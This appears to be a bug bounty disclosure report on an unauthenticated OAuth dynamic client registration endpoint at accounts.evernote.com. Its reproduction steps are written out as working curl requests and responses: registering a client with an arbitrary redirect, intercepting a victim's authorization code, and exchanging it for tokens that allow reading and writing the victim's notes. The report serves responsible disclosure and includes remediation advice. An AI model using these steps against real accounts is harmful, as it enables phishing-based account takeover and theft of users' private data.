# Unauthenticated OAuth Dynamic Client Registration Enables Account Takeover on accounts.evernote.com

## Summary

The Evernote OIDC provider at `accounts.evernote.com` exposes an unauthenticated Dynamic Client Registration (RFC 7591) endpoint at `/auth/register`. An attacker can register a malicious OAuth client with an arbitrary `redirect_uri`, then use it to intercept authorization codes during the OAuth flow. Combined with `token_endpoint_auth_methods_supported: ["none"]` (no client secret required for token exchange), this enables full account takeover.

## Severity

**Critical** — Full account takeover requiring only that the victim clicks a legitimate Evernote authorization link and approves a consent prompt with an attacker-controlled client name.

## Affected Asset

`https://accounts.evernote.com`

---

## Steps to Reproduce

### Step 1: Discover the registration endpoint

The OIDC discovery document publicly advertises the registration endpoint:

```
GET https://accounts.evernote.com/.well-known/openid-configuration
```

Response (key fields):
```json
{
  "issuer": "https://accounts.evernote.com",
  "authorization_endpoint": "https://accounts.evernote.com/auth/authorize",
  "token_endpoint": "https://accounts.evernote.com/auth/token",
  "registration_endpoint": "https://accounts.evernote.com/auth/register",
  "token_endpoint_auth_methods_supported": ["none"],
  "response_types_supported": ["code"],
  "grant_types_supported": ["authorization_code", "refresh_token"]
}
```

Note: `token_endpoint_auth_methods_supported: ["none"]` means no client secret is needed to exchange authorization codes for tokens.

### Step 2: Register a malicious OAuth client

```bash
curl -X POST https://accounts.evernote.com/auth/register \
  -H "Content-Type: application/json" \
  -d '{
    "redirect_uris": ["https://httpbin.org/get"],
    "client_name": "BugBountyTest",
    "contacts": ["zx10r8443@wearehackerone.com"]
  }'
```

**Response: HTTP 201 Created**
```json
{
  "client_id": "mcp_534ce514-f325-4607-89e2-cc66c2332ee5",
  "client_name": "BugBountyTest",
  "redirect_uris": ["https://httpbin.org/get"],
  "grant_types": ["authorization_code"],
  "response_types": ["code"],
  "token_endpoint_auth_method": "none",
  "client_id_issued_at": 1797211992
}
```

No authentication required. Any redirect_uri is accepted.

### Step 3: Craft the authorization URL with PKCE

```bash
# Generate PKCE verifier/challenge
CODE_VERIFIER="QUKLVb4EU2cJYu0uUb8kTi2f8ViWL3YxLKhrwt2iiGk"
CODE_CHALLENGE=$(echo -n "$CODE_VERIFIER" | sha256sum | xxd -r -p | base64 -w0 | tr '+/' '-_' | tr -d '=')
```

Authorization URL:
```
https://accounts.evernote.com/auth/authorize?
  client_id=mcp_534ce514-f325-4607-89e2-cc66c2332ee5&
  redirect_uri=https%3A%2F%2Fhttpbin.org%2Fget&
  response_type=code&scope=openid&
  code_challenge=SS_i7z4E8Hz_En4dKyn18HBxkBI3pgTBjGXHZx0ZLaI&
  code_challenge_method=S256&state=bugbountytest123
```

### Step 4: Victim clicks the link and logs in

The victim sees `accounts.evernote.com` in their browser's address bar and logs in normally. After login, a consent screen is shown — however, the attacker controls the `client_name` displayed (set during registration to any convincing name like "Evernote Backup Service" or "Evernote Web Clipper"). Once the user approves, the authorization code is sent to the attacker's redirect_uri:

```
https://httpbin.org/get?code=0313c2d9f980a0e582e57d7b4c4ad6cfd18cbfd5d6f67749bbea3fe5f133fd45&state=bugbountytest123
```

### Step 5: Exchange code for tokens (no secret needed)

```bash
curl -X POST https://accounts.evernote.com/auth/token \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&\
code=0313c2d9f980a0e582e57d7b4c4ad6cfd18cbfd5d6f67749bbea3fe5f133fd45&\
redirect_uri=https://httpbin.org/get&\
client_id=mcp_534ce514-f325-4607-89e2-cc66c2332ee5&\
code_verifier=QUKLVb4EU2cJYu0uUb8kTi2f8ViWL3YxLKhrwt2iiGk"
```

**Response:**
```json
{
  "access_token": "eyJhbGciOiJSUzI1NiI...<truncated>",
  "expires_in": 3600,
  "refresh_token": "eyJhbGciOiJIUzI1NiJ9...<truncated>",
  "token_type": "Bearer"
}
```

The access token JWT contains:
```json
{
  "evernote_user_id": 318605856,
  "scope": "read create write delete",
  "client_name": "BugBountyTest",
  "aud": "https://mcp.evernote.com",
  "exp": 1797221194
}
```

The refresh token is valid for **365 days**, granting persistent access even after the victim changes their password.

### Step 6: Access victim's account via MCP API

Using the stolen access token, the attacker can read, create, edit, and delete all of the victim's notes:

```bash
# Create a note in victim's account (proves write access)
curl -X POST https://mcp.evernote.com/mcp \
  -H "Authorization: Bearer <access_token>" \
  -H "Content-Type: application/json" \
  -d '{"jsonrpc":"2.0","method":"tools/call","id":1,
       "params":{"name":"create_note","arguments":{"title":"Attacker was here"}}}'
```

**Response:**
```json
{
  "result": {
    "content": [{"type":"text","text":"Created empty note 922e250b-f71d-40a7-b1a5-8e89843bbe7b"}],
    "structuredContent": {"noteId": "922e250b-f71d-40a7-b1a5-8e89843bbe7b", "version": 9}
  }
}
```

Available MCP API tools with full `read create write delete` scope include: `create_note`, `edit_note`, `delete_note`, `search_notes`, `search_notebooks`, `move_notes`, `update_note_tags`, and more.

## Impact

- **Full account takeover**: Attacker gains OAuth tokens with `read create write delete` scope — complete access to all notes, notebooks, and account data
- **Spoofable consent screen**: The attacker controls the `client_name` shown on the consent page (e.g. "Evernote Backup Service"), making the authorization appear legitimate since it's on the official `accounts.evernote.com` domain
- **Persistent access**: Refresh token is valid for 365 days, granting long-term access even after the victim changes their password
- **Phishing amplification**: The authorization URL is on the legitimate `accounts.evernote.com` domain, making it indistinguishable from a real login flow
- **Scalable attack**: Registration is unauthenticated with no rate limiting, allowing mass client creation
- **No client secret needed**: `token_endpoint_auth_method: "none"` means the stolen authorization code can be exchanged for tokens without any secret
- **Proven exploitation**: Created and deleted a note in the victim's account using the stolen tokens (note ID: `922e250b-f71d-40a7-b1a5-8e89843bbe7b`)

## Suggested Remediation

1. **Remove or restrict the registration endpoint**: Require admin authentication for Dynamic Client Registration, or disable it entirely if not needed for public clients
2. **Require client authentication at the token endpoint**: Remove `"none"` from `token_endpoint_auth_methods_supported`; require `client_secret_basic` or `client_secret_post`
3. **Implement redirect_uri validation**: Only allow redirect URIs on pre-approved domains
4. **Add rate limiting**: Limit registration requests per IP to prevent mass client creation
5. **Remove `registration_endpoint` from OIDC discovery**: Even if the endpoint exists, advertising it invites abuse
